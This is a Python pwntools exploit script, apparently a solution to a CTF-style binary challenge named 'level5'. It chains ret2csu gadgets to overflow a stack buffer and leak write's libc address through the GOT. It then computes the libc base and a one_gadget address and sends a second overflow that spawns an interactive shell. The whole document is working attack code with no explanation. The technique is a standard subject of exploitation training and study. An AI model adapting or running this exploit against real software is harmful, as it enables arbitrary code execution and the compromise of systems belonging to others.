from pwn import *

elf = ELF("./level5")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
p = process("./level5")

csu_pop = 0x40061A
csu_call = 0x400600
offset = 0x88
main_addr = elf.symbols["main"]
write_got = elf.got["write"]

def csu_payload(rbx, rbp, r12, r13, r14, r15, ret_back):
    payload = b"A" * offset
    payload += p64(csu_pop)
    payload += p64(rbx)
    payload += p64(rbp)
    payload += p64(r12)
    payload += p64(r13)
    payload += p64(r14)
    payload += p64(r15)
    payload += p64(csu_call)
    payload += b"A" * 0x38
    payload += p64(ret_back)
    return payload

p.recvuntil(b"Hello, World\n")

payload1 = csu_payload(0, 1, write_got, 8, write_got, 1, main_addr)
p.send(payload1)

write_leak = u64(p.recv(8))
libc_base = write_leak - libc.sym["write"]
one_offset = 0xf8463
one_gadget = libc_base + one_offset

print(f"write leak: {hex(write_leak)}")
print(f"libc base: {hex(libc_base)}")
print(f"one_gadget: {hex(one_gadget)}")

p.recvuntil(b"Hello, World\n")
payload = b"A" * offset + p64(one_gadget)
p.send(payload)

p.interactive()
